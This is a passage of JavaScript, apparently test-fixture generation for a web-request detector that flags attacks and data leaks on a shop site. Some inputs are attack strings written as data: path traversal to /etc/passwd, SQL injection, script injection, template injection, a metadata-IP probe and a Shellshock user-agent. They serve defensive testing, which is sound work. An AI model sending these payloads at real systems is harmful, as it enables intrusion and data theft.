        ...(name === "" ? [] : [isOne([FORM_TYPE, `login=ana&${name}=a`], [FORM_TYPE, `login=ana&${name}=b`])]), isOne([JSON_TYPE, JSON.stringify({ [name]: "a" })], [JSON_TYPE, JSON.stringify({ [name]: "b" })]), isOne([JSON_TYPE, JSON.stringify({ a: { b: [{ [name]: 1 }], c: 1 } })], [JSON_TYPE, JSON.stringify({ a: { b: [{ [name]: 2 }], c: 1 } })])]),
    ...[['{"uuid":"a"}', '{"uuid":"b"}'], ["state=a", "state=b"], ["", " "], ["[1]", "[2]"], ["null", "true"], ["not a form at all", "nor this"], ['{"a":1}', '{ "a" : 1 }'], ["a=1&b=2", "a=1&b=2&"], ['{"password":"a', '{"password":"b']].map(([one, other]) => isOne(["", one], ["", other])),
];

// ---- whose a telephone in an answer is, letter by letter: the random answers of plugin/test/whose.test.ts, whole and cut in the middle, and what is no JSON

const OF_PLACES = ["venue", "store", "stores", "office", "agencies", "location", "Location", "locations", "my.store", "a/shops"];
const OF_OTHERS = ["people", "crew", "bookings", "data", "items", "contact", "address", "geometry", "x", "", "stre\\et", 'a"b', "{", "a\u00f1o", "0", "7"];
const SAYS_OF_ITSELF = [
    ["street", "Calle Real 1"], ["street", ""], ["city", null], ["lat", -96.7], ["lng", true], ["coordinates", [-1, 2]], ["address", {}], ["address", []], ["direcci\u00f3n", "Calle Real 1"], ["address", "ana@mail.net"], ["address", `${"\u00f1".repeat(199)}@`], ["address", `${"\u00f1".repeat(201)}@`], ["CITT\u00c0", "\u00f1"],
    ["last_name", "Ruiz"], ["last_name", ""], ["pr\u00e9nom", "Ana"], ["nickname", "Ana"], ["note", 'a "quoted" } and { \\'], ["note", "\\"], ["note", "]["], ["note", '"phone":"+99 999 999 999"'],
];
function madeAnswer(draw, names, depth = 0) {
    const all = [];
    for (let left = draw(5); left > 0; left--) {
        const what = draw(10);
        all.push(what < 3 ? ["phone", `+34 ${100_000_000 + draw(1e8)}`] : what < 6 || depth > 5 ? SAYS_OF_ITSELF[draw(SAYS_OF_ITSELF.length)] : [names[draw(names.length)], what < 8 ? madeAnswer(draw, names, depth + 1) : Array.from({ length: draw(3) }, () => madeAnswer(draw, names, depth + 1))]);
    }
    return Object.fromEntries(all);
}
const ANSWERS = ["/api/x", "/api/stores", "/api/shop/oaxaca", "/api/orders", "/api/admin/stores", "/api/stores/7/guests", "/api/stores/7/details", "/api/shop/customers"].flatMap((address, at) => {
    const draw = lot(7000 + at);
    return Array.from({ length: 700 }, (_, time) => {
        const names = time % 10 === 0 ? OF_OTHERS : [...OF_PLACES, ...OF_OTHERS];
        const text = JSON.stringify(draw(3) === 0 ? Array.from({ length: draw(4) }, () => madeAnswer(draw, names)) : madeAnswer(draw, names), null, draw(2) * 2);
        return [address, time % 3 === 0 ? text.slice(0, draw(text.length + 1)) : text];
    });
}).concat(["", "}", "]]]}", '"', '"\\', '{"a', "{]", '"a":}', '"a":}{"b":1}', "[[[[", '{"a":"\\\\"}', "name,phone\nHall,+52 951 000 001\n", '{"stores"  : {"phone":"1"} }', '{"stores"           : {"phone":"1"} }', '{"street" : "9-18"}', `{"street":"${"\u00f1".repeat(199)}@"}`, `{"street":"${"\u00f1".repeat(200)}@"}`, `{"street":"${"\u00f1".repeat(201)}@"}`, "[".repeat(60_000) + '{"stores":{"a":1}}']
    .flatMap((text) => ["/api/x", "/files/stores.csv", "/api/shop/x", "/api/stores/12/", "/api/stores/3f2a9c1e-8b7d-4c6f-9a0b-1d2e3f4a5b6c/contact.json", "/stores/12/34", "/12/34", "/", ""].map((address) => [address, text])));
const inShort = (text) => sha256(text).slice(0, 16);

/** What somebody writes who looks for something, or writes to somebody. */
const PEOPLES_WORDS = ["oak chair", "O'Hara", "Café-Tisch, rund", "стул", "椅子", "50 cm & more?", "ana@mail.net", '27" monitor', "C#", "kids' shoes", "50% off", "table (round)", "sofa – grey", "$50", "1/2 inch", "size 38.5", "l’école", "a\nb", "\u00a0x\u2003", "\ufeffx", "#7", "Größe 42", "नमस्ते दुनिया", "😀", "🪑🛋️ chairs", "👩‍🌾", "wow‼️", "a_b", "“oak”", "4×4", "½ price", "5* hotel", "rock ’n’ roll", ""];
const small = {
    whose: ANSWERS.map(([address, text]) => [address, text, inShort(whose.withoutPlaces(text, address))]),
    tried: TRIED,
    sent: SENT.flatMap(([type, text, isCut]) => SENDERS.map((who) => [type, text, isCut, who.isBare, who.isTool, who.isPassingOn === true, sent.signsInSent(type, text, isCut, who).map(({ sign, about }) => [sign, about])])),
    senders: SENDERS.map((who) => [who.isBare, who.isTool, who.isPassingOn === true]),
    ways: WAYS_SEEN,
    read: READ.flatMap(([type, text]) => [0, 1, 2, 3, 7, 50].map((size) => [type, text, size, ...readIn(type, text, size)])),
    noText: FIRST.map(([type, first]) => [type, Buffer.from(first).toString("base64"), reading.isNoText(type, new Uint8Array(first))]),
    words: { who: WHO_WRITES.map(([headers, { isBare, isTool }]) => [headers, isBare, isTool]), names: WRITTEN_IN, all: ORDINARY_WORDS.map((said) => [said, WHO_WRITES.map(([headers, who]) => WRITTEN_IN.map((name) => { const field = `${name}=${inQuery(said)}`; return [hunt.signsOf({ method: "GET", target: `/shop?${field}`, headers: H(headers) }).map(asFound).sort(), sent.signsInSent(FORM_TYPE, field, false, who).map(({ sign }) => sign).sort()]; }))]) },
    patterns: PATTERNS,
    ordinary: rules.ORDINARY,
    plain: each(["", "blue", "TV-55", "2026-12-23", "12.50", "12,5", "ana.lopez@mail.example.com", "9f1c2d3e-4b5a-4c6d-8e7f-0a1b2c3d4e5f", "169.254.169.254", "boot.ini", "1 or 1=1", "a+or+1=1", "@@version", "%27", "a'", "x;id", "ana+shop@mail.net", "information_schema", "../a", "a\n", "a\n-- ", "a".repeat(64), "a".repeat(65), "é", "ANA@MAIL.NET", "a@b"], (text) => rules.rules().signs.plain.test(text)),
    allItSays: each(["", "x' or 1=1", "the way", "the way of the", "Hola, gracias", "¿como? ¡que!", "the_the", "the\nway", "a\nb\nc", " \n a \n ", "a".repeat(1000), "a".repeat(1001), "é".repeat(1000), "é".repeat(1001), "🎄".repeat(500), "🎄".repeat(501), "ÉL Y LA", "LOS that WERE", "don’t…it’s", "the　the", "der1die2das"], (text) => hunt.isAllItSays(text)),
    through: [[null, REACTS.flatMap((text) => [["POST", "/", {}, text], ["GET", "/?a=" + encodeURIComponent(text), {}, null]])], [withHoles, THROUGH]].map(([text, asked]) => [text, asked.map(([method, target, headers, said]) => [method, target, headers, said, hunt.goesThroughKnownHole({ method, target, headers: H(headers) }, said, text === null ? undefined : rules.readRules(text))])]),
    newer: Object.entries(NEWER).map(([what, text]) => [what, text, becomes(text)]),
    loot: LOOT.map(([at, type, text, search, isTold]) => [at, type, text, search, isTold, lootOf(at, type, text, search, isTold), leaks.tellsOfSeveral(text, "shop.acme-store.com", search.toLowerCase())]),
    mayHoldLoot: ["/api/openapi.json", "/openapi.yaml", "/openapi/rest-api.json", "/v2/swagger.json", "/docs/api-docs.json", "/jobs.feed.json", "/feed.json", "/news/feed.json", "/News/Feed.JSON", "/my-feed.csv", "/feeds.json", "/swagger.yml", "/swagger/customers.json", "/apidoc.json", "/openapi.json/customers", "/api/customers", "/export/customers.json", "/api/feedback", "/data.csv", "/api/docs/customers", "/node_modules/a/data.json", "/api/feed.json\n", "/robots.txt", "/pricing", "/files/prices.csv", "/api/x", "/api/feed", "/feed.json", "/data.JSON", "/manifest.json", "/.env", "/a/backup.sql", "/api/sitemap.xml", "/x.csv/", "/x.pdf"].flatMap((at) => [true, false].map((api) => [at, api, leaks.mayHoldLoot(at, api)])),
    lookedThrough: each(["text/html", "text/event-stream", "image/png", "application/json; charset=utf-8", "", " ", "text/csv", "text/x-component", "application/x-ndjson", "application/pdf", "application/xhtml+xml", "application/xml", "multipart/x-mixed-replace; boundary=x"], leaks.isLookedThrough),
    nobodys: SHOWN.flatMap((headers) => ["/api/orders", "/api/export.csv?token=9f3a", "/api/orders?email=ana@mail.net&page=2", "/api/orders?my%5Fkey=1", "/api/orders?a=token"].map((address) => [headers, address, hunt.isNobodys(H(headers), new URL(address, "https://shop.example.com"))])),
    doors: each(DOORS, (address) => hunt.doorNamed(address)),
    ownKeys: [...SHOWN, ...["xc-token", "x-custom-ip-authorization", "x-csrf-token", "x-shop-secret", "x-signature", "x-monkey", "x-original-url", "x-forwarded-password", "authorization", "cookie", "x-http-method-override"].map((name) => ({ [name]: "127.0.0.1" }))].flatMap((headers) => ["/api/orders", "/api/orders?key=right", "/api/orders?consumer_key=ck_1&consumer_secret=cs_1", "/api/orders?page=2&monkey", "/api/orders?access%5Ftoken=", "/api/orders?a=token&page=key"].map((address) => [headers, address, hunt.keyMark(H(headers), hunt.queryOf(new URL(address, "https://shop.example.com"))) !== undefined])),
    keysSent: each([
        ...[{ _SessionToken: "r:0f8e7d6c" }, { apiKey: "0f8e7d6c5b4a" }, { password: "0f8e7d6c5b4a" }, { csrfToken: "0f8e7d6c5b4a" }, {}, { "api-key": "0f8e7d6c" }, { api_key: "0f8e7d6" }, { monkey: "0f8e7d6c5b4a" }, { a: { token: "0f8e7d6c5b4a" } }, { token: 12345678 }, { _JavaScriptKey: "0f8e7d6c5b4a3928", _method: "GET" }, { secret: "0f8e7d6c5b4a" }, { "9key": "0f8e7d6c5b4a" }, { key: 'with "quotes" in it' }, { "a token": "0f8e7d6c5b4a" }].map((said) => JSON.stringify(said)),
        '{ "token"  :  "0f8e7d6c5b4a" }', '{"token":\n"0f8e7d6c5b4a"}', "token=0f8e7d6c5b4a", `{"pad":"${"x".repeat(7980)}","token":"0f8e7d6c5b4a"}`, `{"pad":"${"x".repeat(7900)}","token":"0f8e7d6c5b4a"}`, `{"token":"${"x".repeat(1001)}"}`, "",
    ], hunt.showsKeyIn),
    moreThanWords: each([...PEOPLES_WORDS, "chair (oak) = ?", "a'||'b", "chair--", "<b>chair</b>", "%27", "{{7*7}}", "../chair", "'", "a''b", "http://a.example", "a&&b", "1;2", "5 \" pipe", "f(x)", "( x", "x )(", "'tis", "\"oak\"", "$x", "US$", "a|b", "a\\b", "[a]", "~x", "`x`", "s'", "s'x", "7*7*", "50%27", "%2e"].flatMap((words) => [`/x?q=${inQuery(words)}`, `/x?page=2&message=${inQuery(words)}`, `/x?id=${inQuery(words)}`, `/x?$filter=${inQuery(words)}`, `/x?q=${inQuery(words).replaceAll("%20", "+")}&q=7`, `/api/posts/${inQuery(words).replaceAll(".", "%2e")}`, `/x?filters[slug][$eq]=${inQuery(words)}`]).concat([
        "/x?q=%ff%fe", "/x?q", "/x?=x(", "/x?q=a%E9", "/x", "/api/caf%E9", "/api/posts/", `/x?q=${"a%20".repeat(200)}(`, ...["query", "filter", "where", "slug", "Slug", "a.handle", "handles", "permalink[]", "search", "$search", "title", "comment"].flatMap((name) => ["/graphql", "/api/gql/x", "/x", "/api/graphqls"].map((at) => `${at}?${name}=${inQuery("{ a(b: 3) }")}`)),
    ]), (address) => hunt.moreThanWords(new URL(`https://shop.example.com${address}`)) ?? null),
    shownToAll: each(["/api/articles/17", "/api/articles/17/", "/api/articles", "/api/orders/17", "/api/posts/.env", "/items/posts/a%20b", "/wp-json/wp/v2/pages/7", "/api/users/posts/7", "/api/customers/7", "/api/Category/7", "/api/art%C3%ADculos/7", "/api/news/x/y", `/api/items/${"a".repeat(80)}`, `/api/items/${"a".repeat(81)}`, "/items/17?x=1", "/", ""], hunt.isShownToAll),
    inTheThingsName: ["/api/posts/.git%2Fconfig", "/api/posts/..%2F..%2Fetc%2Fpasswd", "/api/posts/1'OR'1'='1", "/api/posts/%3Cscript%3Ealert(1)%3C%2Fscript%3E", "/api/posts?slug=.git/config", "/api/posts?slug=../../etc/passwd&page=2", "/api/posts?filters%5Bslug%5D%5B%24eq%5D=../../etc/passwd", "/api/posts?id=../../etc/passwd&slug=x", "/api/posts/..%2F..%2Fetc%2Fpasswd?id=../../etc/passwd", "/..%2F..%2Fetc%2Fpasswd/x", "/api/posts/x?slug", "/api/posts/a%0d%0ab", "/x"].flatMap((target) => [["GET", {}], ["TRACE", {}], ["GET", { "x-http-method-override": "DELETE" }], ["GET", { "user-agent": "() { :; }; /bin/id" }]].map(([method, headers]) => {
        const asked = { method, target, headers: H(headers) };
        return [method, target, headers, hunt.inTheThingsName(hunt.signsOf(asked), asked).map((entry) => [entry.sign, entry.isPassedOn === true]).sort()];
    })),
    guesses: GUESSES.flatMap((one, at) => GUESSES.slice(at).map((other) => [one, other, hunt.guessMark(H(one)) === hunt.guessMark(H(other))])),
    askedAsStranger: each(["", "?page=2&sort=name", "?id=7&token=abc", "?key=right&page=2", "?consumer_key=ck_1&consumer_secret=cs_1&number=K7", "?email=ana@mail.net&number=1041", "?a[]=1&a[]=2&&b", "?access%5Ftoken=x&x=1", `?q=${"a".repeat(496)}`, `?q=${"a".repeat(497)}`, "?q=caf%C3%A9&code=7", "?monkey=1&turkey_key=2"], (search) => hunt.strangersSearch(new URL(`https://shop.example.com/x${search}`)) ?? null),
    ofMany: each(["oak-chair", "iphone-15", "prices", "order-items", "red-bike/", "desk", "desk-2", "2026", "users_2", "7", "", "aBcDeFgHiJ", "x1", "gloves_l", "api-keys", "companies-2", "caf%C3%A9-men%C3%BA"], hunt.isOneOfMany),
    inShort: each([`/api/${"a".repeat(180)}`, `/api/${"a".repeat(230)}`, `/api/${"a".repeat(260)}?page=2`, `/api/${"a".repeat(400)}/7`, `/api/${"a".repeat(3000)}`, "/api/orders/7", `/api/orders/7?q=${"a".repeat(500)}`, `/api/${"a".repeat(195)}?q=${"b".repeat(200)}`, `/api/${"a".repeat(196)}?q=${"b".repeat(200)}`], (target) => hunt.inShort(new URL(`https://shop.example.com${target}`))),
    shelves: each(["/", "", "/blog", "/blog/", "/blog/red-bike", "/blog/red-bike/", "/blog/2026/12/red-bike", "/api/users", "/api/v1/users", "/API/V1/users", "/api/rest/v2/users/", "/public/api/x", "/api/v123/users", "/api/v1beta/users", "/api/users/ana", "/shop/api/users", "//red-bike", "/blog//", "/blog//x", "/api/products/oak-chair", `/${"a".repeat(199)}/x`, `/${"a".repeat(200)}/x`, "/blog/admin?x", "/api\n/x", "/blog/red%2Fbike", "/wp-json/wp/v2/posts/7"], (at) => { const thing = hunt.shelfOf(at); return thing === null ? null : [thing.shelf, thing.name]; }),
    named: each(["/api/v1/userAccounts", "/api/apiKeys", "/api/getAllUsers", "/api/redBike", "/api/%61piKeys", "/", "", "/api/keys", "/api/api-keys", "/api/red-bike", "/@acme%2fbutton", "/@acme%2Fbutton-ax", "/api/packages/@acme%2futils", "/api/v1/users", "/api/v1/ab", "/api/v1/user_accounts.json", "/api/caf%C3%A9", "/api/%D0%BA%D0%BE%D1%82", "/api/a%ff%fekeys", "/api/%ff%fe", "/api/list/", "//", "/api/x1y2", "/api/keys?x", `/api/${"a".repeat(300)}`, `/api/${"ab-".repeat(100)}`, "/api/backup.zip", "/api/admin.php", "/api/orders-export-2026", "/team/shop.git/info/refs"], hunt.isNamedByItself),
    lists: each(["/api/order", "/api/payments", "/api/pages/clients", "/api/bills", "/api/refund", "/api/user/list", "/api/customer.json", "/api/payroll", "/api/kunden/export", "/api/users/ana7ramos", "/api/patients.csv", "/api/clienti", "/api/salaries", "/api/people", "/api/customers", "/api/v2/users/export", "/api/users.json", "/v1/invoices/list", "/api/clientes/", "/api/customers/", "/api/customers/7", "/api/customers/ana", "/api/users/me", "/api/listings/red-bike", "/api/plumbers/leeds", "/api/clubs/chess-club", "/api/team", "/api/orders/9f8e7d6c-1b2a-4c3d-8e9f-0a1b2c3d4e5f", "/api/orders", "/api/orders/all.csv", "/api/orders/export.csv/", "/API/Customers/SEARCH", "/api/customers2", "/api/2026/customers", "/api/customers/2026/all", "/api/products", "/", "", "/api/pedidos", "/api/usuarios/lista", "/api/members", "/api/patients", "/api/clients", "/api/clients/find", "/api/customers.exportable", "/api/customers.json\n", "/api/getAllUsers", "/api/order_details", "/data/clientes.json"], hunt.isAListOfPeople),
    asRuled: each(["customerId", "Customer-ID", "billingEmailAddress", "a b  c", "x", "", "ABC", "aB", "a--b", "CONTRASEÑA", "a".repeat(120)], hunt.asRuled),
    toldOf: each(TOLD_OF, (address) => hunt.wasToldOf(new URL(address, "https://shop.example.com"))),
    tools: each(AGENTS.flatMap((agent) => [{ "user-agent": agent }, { "user-agent": agent, accept: "*/*", "accept-encoding": "gzip", connection: "close", cookie: "session=1" }]), (headers) => [hunt.isTool(H(headers)), hunt.toolMark(H(headers)) ?? "", hunt.looksOfTool(H(headers))]),
    inert: INERT.map(([type, text]) => [type, text, MAZES, inert.isInertPage(type, text, (address) => address.startsWith(MAZES))]),
    robots: ROBOTS.flatMap((original) => [["/x/"], [], ["/x/", "/y/z"]].map((paths) => [original, paths, core.withRules(original, paths)])),
    links: ["/shop/list", "/", "/a/b/"].map((at) => [PAGE, at, "shop.example", [...held.linksIn(PAGE, at, "shop.example")].sort()]).concat([[PAGE, "/x", "", [...held.linksIn(PAGE, "/x", "")].sort()]]),
    byLink: each(["/a/../b?x=1", "../../up", "/en/", "https://shop.example", "https://shop.example?x=1", "HTTPS://SHOP.EXAMPLE/A", "http://shop.example:80/x?y=1", "https://user@shop.example/z?y=1", "/a b", "/a%20b?c=d", "\\\\elsewhere\\x", "/x?y=%zz", "/x?" + "a=1&".repeat(40), "?"], (written) => held.saidByLink(written, "/en/list", "shop.example")),
    searches: ["/list", "/catalog", "/shop/catalog", "/shop/list", "/product.php", "/offers", "/_next/image", "/api/products", "/find"].flatMap((at) => searches.flatMap((search) => [[at, search, 0, held.harmlessPart(search, at, new Set())], [at, search, 1, held.harmlessPart(search, at, LINKED)], [at, search, 2, held.harmlessPart(search, at, { has: () => true })]])),
    places: await Promise.all(places.flatMap((sent) => [0, 1].map(async (withLinks) => { const { plain, names, spelled } = await held.placeOf(sent, withLinks ? LINKED : new Set(), madeUp); return [sent, withLinks, plain, names, spelled ?? null]; }))),
    writtenOut: each(["pricing'", "a%2Fb", "a%zz", "<script>", "a b", "é", "日本", "x&y=(1)*", "%", "\"q\"", "a\\b", "`x`", "{a}", "a^b", "#"], held.writtenOut),
    agents: each(["curl/8.7", "Mozilla/5.0 (X11; Linux) <script>alert('1')</script>", "a\"b`c$d{e}f\\g", "é ü", "x".repeat(600), ""], held.plainAgent),
    preferences: each(["", "lang=es", "session=1; theme=dark ; lang=pt-BR", "lang=es'; theme=neon; currency=EUR;country=es", "NEXT_LOCALE=en; wp-wpml_current_language=fr", "lang", "lang=es=1"], held.preferencesIn),
    newCookies: [[["a=1; Path=/", "b=2"], "a=9"], [["a=1"], ""], [["a=1"], null], [[" sid = x; HttpOnly"], "sid=1; x=2"], [[], "a=1"]].map(([given, has]) => [given, has ?? "", held.newCookies(given, has)]),
    refusals: WORDS.flatMap((words) => [400, 401, 403, 404, 405, 409, 415, 422, 429, 500].map((status) => [words === null ? null : { status: words.status, type: words.type, body: words.body, path: words.pathname }, status, "/api/orders/7", held.refusalLike(words, status, "/api/orders/7", 1_798_000_000_123)])),
    said: TEXTS.flatMap((text) => ["GET", "POST"].flatMap((method) => [true, false].map((isHtml) => [text, NAMES, method, isHtml, held.saidOf(text, NAMES, method, isHtml)]))),
    signIns: BODIES.map(([type, body]) => [type, body, held.wrongSignIn(type, body, () => "made-up")]),
    proofs: each(["", "XSRF-TOKEN=abcdefgh%3D; session=1", "csrftoken=short", "a.csrf=0123456789; b_csrf-x=0123456789; c=1; d-xsrf=0123456789; e-csrf=0123456789; f-csrf=0123456789", "csrf=a b c d e f g h"], held.proofCookies),
    strangers: STRANGERS.flatMap((headers) => [[PROXY, ""], ["", ""], [PROXY, "shop.example.com"]].map(([address, site]) => { const kept = inner.strangersHeaders(H(headers), { address, site }, true); if (!("x-forwarded-for" in headers)) delete kept["x-forwarded-for"]; return [headers, address, site, kept]; })),
    signs: targets.concat(LINKS, NAMELESS, aroundIt, BEHIND, [...SAID, ...BUILT_THINGS.map((said) => ["x", said]), ...BUILT_THINGS.map((said) => ["q", said])].map(([name, value]) => `/shop?${inQuery(name)}=${inQuery(value)}`)).flatMap((target) => [["GET", {}], ["GET", { "user-agent": "curl/8.9.1" }], ["GET", { "user-agent": "curl/8.9.1", authorization: "Bearer a" }], ["GET", { ...says("same-origin"), cookie: "session=1" }], ["POST", says("same-origin")]].map(([method, headers]) => [method, target, headers])).concat(headerSets.flatMap((headers) => ["/", "/api/admin/x", "/x?id=1%27", "/search?q=x%27%20union%20select%201,2,3--"].map((target) => ["GET", target, asLatin(headers)])), IN_HEADERS.map((headers) => ["GET", "/account", asLatin(headers)]), NAMED.map((headers) => ["GET", "/", headers]), methods.flatMap((method) => ["/", "/api/admin/x"].map((target) => [method, target, {}])), PUT_AT.flatMap((target) => [["PUT", target, {}], ["put", target, {}], ["PUT", target, { authorization: "Basic a" }], ["PUT", target, { cookie: "_ga=1" }], ["GET", target, {}], ["POST", target, {}]])).map(([method, target, headers]) => [method, target, headers, hunt.signsOf({ method, target, headers: H(headers) }).map(asFound).sort()]),
    took: ["/login", "/konto", "/api/login", "/"].flatMap((p) => [200, 201, 204, 301, 302, 303, 304, 400, 401, 403, 500].flatMap((status) => ["", "text/html; charset=utf-8", "application/xhtml+xml", "Application/JSON"].flatMap((type) =>
        ["", "/", "/account", "/account?login=1", "/login", "/login?error=1", "/en/login#wrong", "login", "?error=1", "#wrong", "konto", "/konto", "/konto?falsch", "/konto/uebersicht", "https://shop.example.com", "https://shop.example.com/", "https://shop.example.com/login", "https://shop.example.com/konto?x", "//app.example.com/home", "HTTPS://shop.example.com?x=/login"]
            .filter((to) => to === "" || (status > 200 && status < 500)).map((to) => [[p, status, type, to], hunt.tookSignIn(p, status, type, to)])))),
    byDigest: each([...paths, "", "/", `/v2/shop/web/blobs/sha256:${sha256("a layer")}`, `/v2/shop/web/blobs/sha256%3A${sha256("a layer")}`, "/p4pclmv1gyja5kzc26npqpia1qqxrf0l.narinfo", `/ac/${sha256("x")}`, `/cache/${sha256("x").slice(0, 32)}`, `/cache/${sha256("x").slice(0, 31)}`, `/objects/9f/${sha256("x").slice(0, 38)}`, `/buildid/${sha256("x").slice(0, 40)}/debuginfo`, `/${sha256("x")}/orders`,
        "/files/3f2b8c1e-5d47-4a90-9c36-7e1f0b2d8a54", "/files/3F2B8C1E-5D47-4A90-9C36-7E1F0B2D8A54.pdf", "/files/3f2b8c1e-5d47-1a90-9c36-7e1f0b2d8a54", "/files/00000000-0000-0000-0000-000000000001", "/files/018f6b1a-5d47-7a90-9c36-7e1f0b2d8a54/pages", "/files/65f1a0c4e4b0a1b2c3d4e5f6", "/wordpress2026fullsitebackupofmonday.zip", `/${"a".repeat(64)}`, `/${"7".repeat(64)}`], (p) => hunt.isNamedByDigest(p)),
    shapes: each(paths, (p) => { const { shape, record } = hunt.shapeOf(p); return [shape, record]; }),
    lures: each(paths, hunt.isLure),
    api: each(paths, hunt.isApi),
    signIn: each(paths, hunt.isSignIn),
    callback: each(paths, (p) => hunt.isCallback("POST", p)),
    byThemselves: each(paths, hunt.isAskedForByItself),
    carriesSignIn: each([{}, { "cf-access-jwt-assertion": "x" }, ...["CF_Authorization", "cf_authorization", "CF_Authorization_x", "CF_AppSession", "cf_clearance", "__cf_bm"].map((name) => ({ cookie: `${name}=x` })), { cookie: "_ga=1" }, { cookie: "_ga=1; session=2" }, { cookie: "PHPSESSID=x" }, { cookie: "wordpress_logged_in_ab=x" }, { cookie: "" }, { cookie: " ; =x" }, { authorization: "Bearer x" }, { "x-api-key": "k" }, { cookie: "theme=dark; lang=es" }, { cookie: "cookie-consent=1" }, { "x-access-token": "t" }, { "x-auth-token": "t" }, { "private-token": "t" }, { "proxy-authorization": "Basic x" }], (headers) => hunt.carriesSignIn(H(headers))),
    tool: each(headerSets.map(asLatin), (headers) => hunt.toolMark(H(headers)) ?? ""),
    alike: [["/api/avatars/anna", "/api/avatars/ben"], ["/u/anna/photo", "/u/ben/photo"], ["/api/anna", "/api/ben"], ["/anna", "/ben"], ["/rest/v2/anna", "/rest/v2/ben"], ["/a/b/c", "/a/x/y"], ["/a/b", "/a/b"], ["/a/b", "/a/b/c"], ["/a/", "/a/b"], ["/API/x/1", "/API/y/1"], ["/", "/a"], ["/a//b", "/a//c"], ["/v1/0", "/v1/00"], ["/x/0", "/x/00"], ["", ""]]
        .flatMap(([one, other]) => [[one, other], [other, one]]).map((pair) => [...pair, hunt.isOneOfAKind(...pair)]),
    old: [...headerSets, { "user-agent": EXPLORER, "accept-language": "en-GB" }, { "user-agent": EXPLORER },
        ...["Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 10.0; WOW64; Trident/7.0; .NET4.0C)", "Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1)", "Mozilla/5.0 (Web0S; Linux/SmartTV) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/79.0.3945.79 Safari/537.36", "Mozilla/5.0 (X11; Linux) Chrome/80.0.1 Safari/537.36"]
            .flatMap((agent) => [{}, { "sec-fetch-site": "same-origin", "sec-fetch-mode": "navigate" }].map((more) => ({ "user-agent": agent, "accept-language": "en-GB", ...more }))), ...["Mozilla/5.0 (X11) Version/1.1", "Mozilla/5.0 (iPhone", "Mozilla/5.0 (X11) Version/15.6 Mobile/1"].flatMap((begins) => ["1", "(iPhone", " OS 1", "a", " ", "1.", " OS 15_8 like Mac", " Safari/604"].map((fill) => ({ "user-agent": begins + fill.repeat(400), "accept-language": "en" }))), ...[50, 60, 61, 200].flatMap((many) => [`Mozilla/5.0 (X11) Version/15.6${"x".repeat(many)} Safari/604.1`, `Mozilla/5.0 (X11) Version/15.6 Mobile/${"x".repeat(many)} Safari/604.1`, `Mozilla/5.0 (iPhone; ${"x".repeat(many - 1)} OS 15_8 like Mac OS X)`]).map((agent) => ({ "user-agent": agent, "accept-language": "en" }))].map(asLatin).flatMap((headers) => [true, false].map((marked) => [headers, marked, hunt.isOldBrowsers(H(headers), marked)])),
    browser: each(headerSets.map(asLatin), (headers) => [hunt.isFromBrowser(H(headers)), hunt.isPartOfAPage(H(headers)), hunt.isOpenedLink("GET", H(headers)), hunt.isNavigation(H(headers))]),
    anothers: each([...headerSets.map(asLatin), { referer: "https://shop.example.com/x" }, { referer: "https://SHOP.example.com/" }, { referer: "https://evil.example/" }, { origin: "null" }, { origin: "https://shop.example.com" }, { origin: "https://shop.example.com:443" }, { origin: "https://shop.example.com:8443" }, { referer: "no address" }, { origin: "https://evil.example", referer: "https://shop.example.com/" }], (headers) => hunt.isAnothersDoing(H(headers), ["shop.example.com", ""])),
    keys: each([["", {}], ["api_key=0123456789abcdef", {}], ["key=short", {}], ["", { authorization: "Bearer 0123456789abcdef" }], ["", { authorization: `Basic ${btoa("somebody-here:0123456789abcdef")}` }], ["", { authorization: "0123456789abcdef" }], ["", { "x-api-key": " 0123456789abcdef " }], ["token=a%2Bb0123456789abc&x=1", { "x-auth-token": "ffffffffffffffff" }]], ([query, headers]) => hunt.keysIn(H(headers), new URL(`https://x.example/${query === "" ? "" : `?${query}`}`), 128)),
    back: [...listIn("hunt.test.ts", "WAYS_BACK"), ...listIn("hunt.test.ts", "NO_WAY_BACK")].flatMap(([, method, target]) =>
        [["cross-site", "navigate", "document"], ["none", "navigate", "document"], ["same-origin", "navigate", "document"], ["cross-site", "cors", "empty"], null].flatMap((said) => ["application/x-www-form-urlencoded", "application/json"].map((type) => {
            const [at, query = ""] = target.split("?"), headers = { "content-type": type, ...(said === null ? { origin: "https://login.example" } : { "sec-fetch-site": said[0], "sec-fetch-mode": said[1], "sec-fetch-dest": said[2] }) };
            return [[method, at, query, headers, hunt.isAnothersDoing(H(headers), ["shop.example.com"])], hunt.isBackFromSigningIn(method, new URL(target, "https://shop.example.com"), H(headers), ["shop.example.com"])];
        }))),
    signedIn: [["/api/login", 200, []], ["/api/login", 401, []], ["/x", 200, ["session=1; HttpOnly"]], ["/x", 200, ["_ga=1; HttpOnly"]], ["/x", 200, ["session=1"]], ["/wp-login.php", 302, []], ["/x", 302, []]].map(([p, status, cookies]) => [p, status, cookies, hunt.isSignedInBy(p, status, cookies)]),
    addresses: each(addresses, (address) => [address_.isPublicAddress(address), hunt.isCloudflare(address), address === "" || address === "nonsense" || address === "256.1.1.1" ? "" : hunt.visitorNetwork(address)]),
    marks: { area: await core.areaMark(SITE_KEY), entrances: await Promise.all([[2968, 0], [2968, 7], [2970, 15]].map(async ([week, number]) => [week, number, await core.entranceMark(SITE_KEY, week, number)])) },
    front: [
        ["203.0.113.5 192.0.2.66", "203.0.113.5", {}], ["203.0.113.5 192.0.2.66", "10.0.0.1", { "x-forwarded-for": "192.0.2.66, 203.0.113.5" }], ["203.0.113.5 192.0.2.66", "10.0.0.1", { "x-forwarded-for": "192.0.2.66, 203.0.113.5, 10.0.0.9" }], ["203.0.113.5 192.0.2.66", "10.0.0.1", { "x-forwarded-for": "192.0.2.66", "x-real-ip": "203.0.113.5" }],
        ["203.0.113.5 192.0.2.66", "10.0.0.1", { "x-forwarded-for": "192.0.2.66", "x-real-ip": "192.0.2.66" }], ["203.0.113.5,2001:db8:1:2::5 192.0.2.66", "104.16.0.9", { "cf-connecting-ip": "2001:db8:1:2::77" }], ["203.0.113.5", "203.0.113.5", {}], ["203.0.113.5 192.0.2.66", "10.0.0.1", { "x-forwarded-for": "192.0.2.66, 203.0.113.5:4711" }], ["203.0.113.5 192.0.2.66", "203.0.113.5", { "x-forwarded-for": "192.0.2.66", via: "x" }],
    ].map(([asked, connected, headers]) => {
        return [asked, connected, headers, core.frontSeen(asked, H(headers), { ...core.visitorConnected(connected, H(headers)), connected })];
    }),
    street: Array.from({ length: 300 }, (_, seed) => streetPlayed(seed + 1)),
